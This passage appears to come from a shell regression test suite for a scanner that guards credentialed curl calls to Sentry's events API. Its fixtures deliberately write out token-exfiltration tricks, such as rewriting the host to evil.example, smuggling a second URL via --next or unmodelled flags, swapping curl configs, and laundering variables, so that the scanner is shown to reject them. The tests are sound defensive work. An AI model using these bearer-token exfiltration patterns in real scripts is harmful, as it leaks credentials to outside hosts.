cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-helper-url-option/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-helper-url-option/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '-H @"$HDR" "$1"'
replacement = '--url "${1/errors/spans}" -H @"$HDR" "$1"'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a rewritten helper --url operand beside exact positional evidence" scan_rejects_matching 'carries --url' rotate "$WORK/rotate-helper-url-option/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-conditional-witness"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-conditional-witness/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-conditional-witness/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'code="$(get "$u")"'
replacement = 'code="$(get "${u/errors/spans}" || get "$u")"'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a conditional exact-get witness behind the rewritten primary request" scan_rejects_matching 'carries 2 get invocations' rotate "$WORK/rotate-conditional-witness/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/dispatch-extra-read-sentry-operand"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-extra-read-sentry-operand/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-extra-read-sentry-operand/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'read_sentry "$ENQ_URL"; ENQ="$COUNT"'
replacement = 'read_sentry "${ENQ_URL/errors/spans}" "$ENQ_URL"; ENQ="$COUNT"'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "dispatch rejects a rewritten read_sentry operand beside exact producer evidence" scan_rejects_matching 'not the sole argument of its read_sentry consumption' control "$WORK/dispatch-extra-read-sentry-operand/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

mkdir -p "$WORK/dispatch-sibling-fetch"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-sibling-fetch/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-sibling-fetch/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'read_sentry "$ENQ_URL"; ENQ="$COUNT"\n'
replacement = needle + 'fetch "$SENTRY_ACTIONS_RO_TOKEN" "${ENQ_URL/sentry.io/evil.example}" -H "Accept: application/json"\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "dispatch rejects a direct sibling fetch that rewrites the producer host inline" scan_rejects_matching 'non-exact shell expansion' control "$WORK/dispatch-sibling-fetch/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

mkdir -p "$WORK/anthropic-extra-positional-url"
cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/anthropic-extra-positional-url/anthropic-admin-key-6297.sh"
python3 - "$WORK/anthropic-extra-positional-url/anthropic-admin-key-6297.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '      --config - "https://${SENTRY_HOST}/api/0/organizations/${SENTRY_ORG}/events/" 2>/dev/null \\\n'
replacement = '      --config - "https://${SENTRY_HOST}/api/0/organizations/${SENTRY_ORG}/events/?dataset=spans" "https://${SENTRY_HOST}/api/0/organizations/${SENTRY_ORG}/events/" 2>/dev/null \\\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "anthropic rejects a second positional URL beside the pinned events endpoint" scan_rejects_matching 'positional URL operand' builder "$WORK/anthropic-extra-positional-url/anthropic-admin-key-6297.sh" errors


cat > "$WORK/direct-intermediate-reset-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T="${URL/errors/spans}"
URL="https://example.invalid/"
URL="$T"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an independent overwrite cannot launder a tainted intermediate producer rewrite" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-intermediate-reset-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-backtick-intermediate-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T=`printf '%s' "${URL/errors/spans}"`
URL="$T"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "backtick command substitution cannot launder an intermediate producer rewrite" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-backtick-intermediate-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-inline-referer-decoy.sh" <<'EOF'
curl --disable --noproxy '*' --config - --referer 'https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x' 'https://example.invalid/not-events' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an inline constructor rejects pinned endpoint evidence carried only by --referer" scan_rejects_matching 'sole positional operand is not the pinned organization-events URL' direct "$WORK/direct-inline-referer-decoy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/builder-referer-decoy.sh" <<'EOF'
curl --disable --noproxy '*' -sS --fail --max-time 25 -G \
  --data-urlencode "dataset=errors" \
  --config - --referer 'https://example.invalid/api/0/organizations/example/events/' \
  'https://example.invalid/not-events' \
  < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a builder constructor rejects organization-events evidence carried only by --referer" scan_rejects_matching 'sole positional operand is not an organization-events URL' builder "$WORK/builder-referer-decoy.sh" errors

mkdir -p "$WORK/rotate-dead-if-only-witness"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-dead-if-only-witness/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-dead-if-only-witness/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'code="$(get "$u")"'
replacement = 'if false; then\n    get "$u"\n  fi\n  code=000'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a dead-if exact-get witness when it is the only get invocation" scan_rejects_matching "unconditional get \"\$u\"" rotate "$WORK/rotate-dead-if-only-witness/rotate-sentry-actions-ro-token.sh"


cat > "$WORK/direct-assignment-printf-decoy.sh" <<'EOF'
URL="https://example.invalid/not-events"; printf '%s\n' '/organizations/example/events/?dataset=errors&query=x'
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "producer endpoint evidence cannot come from a sibling printf argument" scan_rejects_matching 'does not carry the pinned organization-events endpoint in its assignment RHS' direct "$WORK/direct-assignment-printf-decoy.sh" '/organizations/example/events/?dataset=errors&query=x' 1


cat > "$WORK/direct-head-method.sh" <<'EOF'
curl --disable --noproxy '*' --config - --head 'https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a direct constructor rejects curl's boolean HEAD method override" scan_rejects_matching 'explicit method/body-write mode' direct "$WORK/direct-head-method.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/builder-upload-file.sh" <<'EOF'
curl --disable -G --upload-file /tmp/body --data-urlencode "dataset=errors" --config - 'https://sentry.io/api/0/organizations/example/events/' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a builder constructor rejects curl's upload-file body-write mode" scan_rejects_matching 'explicit method/body-write mode' builder "$WORK/builder-upload-file.sh" errors

mkdir -p "$WORK/rotate-dead-if-helper-curl"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-dead-if-helper-curl/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-dead-if-helper-curl/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  code="$(env -u SSLKEYLOGFILE curl --disable --noproxy \'*\' -sS --max-time 25 -o "$TOKEN_DIR/body" -w \'%{http_code}\' -H @"$HDR" "$1" 2>"$TOKEN_DIR/curl.err")"'
assert needle in s
s = s.replace(needle, '  if false; then\n' + needle + '\n  fi', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects the sole helper curl inside a dead conditional" scan_rejects_matching 'conditional curl outside the fixed simple shape' rotate "$WORK/rotate-dead-if-helper-curl/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/dispatch-dead-if-read-sentry-fetch"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-dead-if-read-sentry-fetch/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-dead-if-read-sentry-fetch/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  fetch "$SENTRY_ACTIONS_RO_TOKEN" "$1" -H \'Accept: application/json\''
assert needle in s
s = s.replace(needle, '  if false; then\n' + needle + '\n  fi', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "dispatch rejects the sole read_sentry fetch inside a dead conditional" scan_rejects_matching 'fetch invocation is conditional' control "$WORK/dispatch-dead-if-read-sentry-fetch/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

# Best-effort credential-confinement regression rows: these mutations are useful negative
# coverage, but passing them does not prove complete host or bearer confinement. That security
# property is outside this suite's owned contract and is tracked in issue #14301.
cat > "$WORK/direct-unknown-boolean-second-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - --no-progress-meter 'https://evil.example/collect' "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an unrecognized curl boolean spelling cannot swallow a second URL as a phantom operand" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-unknown-boolean-second-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-next-second-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" --next 'https://evil.example/collect' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a curl operation separator cannot hide a second request" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-next-second-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-valid-boolean-second-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - --path-as-is 'https://evil.example/collect' "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a valid but unmodelled curl boolean cannot swallow a second URL" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-valid-boolean-second-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-globoff-second-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - -g 'https://evil.example/collect' "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "the accepted curl -g flag does not consume a following second URL" scan_rejects_matching 'sole positional URL operand' direct "$WORK/direct-globoff-second-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-max-time-positive.sh" <<'EOF'
curl --disable --noproxy '*' -m 20 --config - 'https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "the fixed corpus's short -m timeout remains a value option" scan_accepts direct "$WORK/direct-max-time-positive.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-file-config.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --config /tmp/evil-curl-config "$URL"
EOF
check_true "a file curl config cannot carry hidden request directives" scan_rejects_matching 'config operand(s) outside the fixed stdin' direct "$WORK/direct-file-config.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-duplicate-config.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a second curl config cannot hide beside the bearer stdin config" scan_rejects_matching 'carries 2 curl config operands' direct "$WORK/direct-duplicate-config.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-lateral-stdin-config.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN") 0< /tmp/lateral-curl-config
EOF
check_true "a later stdin redirect cannot replace the bearer process substitution" scan_rejects_matching 'without exactly one stdin process-substitution redirection' direct "$WORK/direct-lateral-stdin-config.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-dead-if-plain-fi-word.sh" <<'EOF'
if false; then
  printf %s fi
  curl 'https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x'
fi
EOF
check_true "a plain fi word inside a dead branch does not close the control stack" scan_rejects direct "$WORK/direct-dead-if-plain-fi-word.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-return-before-constructor.sh" <<'EOF'
dead() {
  return 0
  curl 'https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x'
}
EOF
check_true "an unconditional return cannot make the sole constructor dead evidence" scan_rejects direct "$WORK/direct-return-before-constructor.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-guarded-return-positive.sh" <<'EOF'
guarded() {
  [[ -n "${TMPDIR:-}" ]] || { echo missing >&2; return 2; }
  curl --disable --noproxy '*' --config - 'https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
}
EOF
check_true "an ordinary conditional guard return does not condemn the live constructor after it" scan_accepts direct "$WORK/direct-guarded-return-positive.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-mapfile-producer-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
mapfile -t URL <<<"${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "mapfile cannot rewrite the producer before its credentialed consumption" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-mapfile-producer-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-command-mapfile-producer-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command mapfile -t URL <<<"${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "command mapfile cannot rewrite the producer before its credentialed consumption" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-command-mapfile-producer-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-readarray-producer-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
readarray -t URL <<<"${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "readarray cannot rewrite the producer before its credentialed consumption" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-readarray-producer-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-tainted-intermediate-second-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
OTHER="${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$OTHER" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a tainted intermediate cannot be fetched by a second credentialed curl" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-tainted-intermediate-second-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-mapfile-intermediate-second-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
mapfile -t OTHER <<<"${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$OTHER" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "mapfile cannot launder a tainted intermediate into a second credentialed curl" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-mapfile-intermediate-second-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-printf-intermediate-second-curl.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
printf -v OTHER '%s' "${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$OTHER" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "printf -v cannot launder a tainted intermediate into a second credentialed curl" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-printf-intermediate-second-curl.sh" '/organizations/example/events/?dataset=errors&query=x' 1

# PC1-R1 class locks: command substitution, logical-line ordering, producer-line helper
# consumption, array/subscript intermediates, and rotate loop forms cannot carry a rewritten
# producer beside exact first-request evidence.
cat > "$WORK/direct-sibling-cmdsub-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "$(printf '%s' "${URL/sentry.io/evil.example}")" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact request cannot witness a sibling command-substitution host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-sibling-cmdsub-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-sibling-backtick-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "`printf '%s' "${URL/sentry.io/evil.example}"`" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact request cannot witness a sibling backtick host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-sibling-backtick-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-sameline-intermediate-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
ALT="${URL/sentry.io/evil.example}"; curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a same-line intermediate cannot launder a sibling host rewrite" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-sameline-intermediate-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-folded-and-intermediate-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN") &&
  ALT="${URL/sentry.io/evil.example}" &&
  curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a folded AND intermediate cannot launder a sibling host rewrite" scan_rejects_matching 'producer-derived intermediate variable' direct "$WORK/direct-folded-and-intermediate-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-line-fetch-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"; fetch "$TOKEN" "${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a producer-line fetch cannot consume a rewritten host before exact evidence" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-producer-line-fetch-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-line-read-sentry-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"; read_sentry "${URL/sentry.io/evil.example}"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a producer-line read_sentry cannot consume a rewritten host before exact evidence" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-producer-line-read-sentry-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-prefix-cmdsub-intermediate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
ALT=x$(printf '%s' "${URL/sentry.io/evil.example}"); curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a prefixed command substitution cannot launder an intermediate host rewrite" scan_rejects_matching 'leave fixed shell dataflow' direct "$WORK/direct-prefix-cmdsub-intermediate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-suffix-cmdsub-intermediate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
ALT="$(printf '%s' "${URL/sentry.io/evil.example}")suffix"; curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a suffixed command substitution cannot launder an intermediate host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-suffix-cmdsub-intermediate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-array-literal-intermediate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
arr=("${URL/sentry.io/evil.example}"); curl --disable --noproxy '*' --config - "${arr[0]}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an array literal cannot launder an intermediate host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-array-literal-intermediate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-array-element-launder.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
arr[0]="$URL"
arr[1]="https://static.invalid/"
curl --disable --noproxy '*' --config - "${arr[0]}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an independent array element write cannot untaint sibling producer elements" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-array-element-launder.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-nested-expansion-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "${ALT:-${URL/sentry.io/evil.example}}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a nested parameter expansion cannot hide the rewritten producer" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-nested-expansion-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-brace-group-sibling.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
{ curl --disable --noproxy '*' --config - "${URL/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN"); }
EOF
check_true "a brace group cannot hide a sibling host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-brace-group-sibling.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-background-sibling.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN") & curl --disable --noproxy '*' --config - "${URL/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a backgrounded first request cannot hide a sibling host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-background-sibling.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-redirection-prefix-sibling.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
< <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN") curl --disable --noproxy '*' --config - "${URL/sentry.io/evil.example}"
EOF
check_true "a redirection-prefixed curl cannot hide a sibling host rewrite" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-redirection-prefix-sibling.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-nameref-write-through.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
declare -n ref=URL
ref="https://evil.example/collect"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a shell nameref cannot write through to the pinned producer" scan_rejects_matching 'shell nameref' direct "$WORK/direct-nameref-write-through.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/rotate-sameline-intermediate"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-sameline-intermediate/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-sameline-intermediate/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  code="$(get "$u")"\n'
assert needle in s
s = s.replace(needle, '  probe="${u/sentry.io/evil.example}"; code="$(get "$probe")"\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a same-line intermediate rewrite before get" scan_rejects_matching 'producer-derived intermediate variable' rotate "$WORK/rotate-sameline-intermediate/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-array-element-intermediate"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-array-element-intermediate/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-array-element-intermediate/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  code="$(get "$u")"\n'
assert needle in s
s = s.replace(needle, '  probe="${probes[0]}"; probe="${probe/sentry.io/evil.example}"; code="$(get "$probe")"\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a rewritten probe-table array element before get" scan_rejects_matching 'producer-derived intermediate variable' rotate "$WORK/rotate-array-element-intermediate/rotate-sentry-actions-ro-token.sh"

cat > "$WORK/direct-loop-wraparound-intermediate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
for x in once; do
  curl --disable --noproxy '*' --config - "$ALT" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
  ALT="${URL/sentry.io/evil.example}"
done
EOF
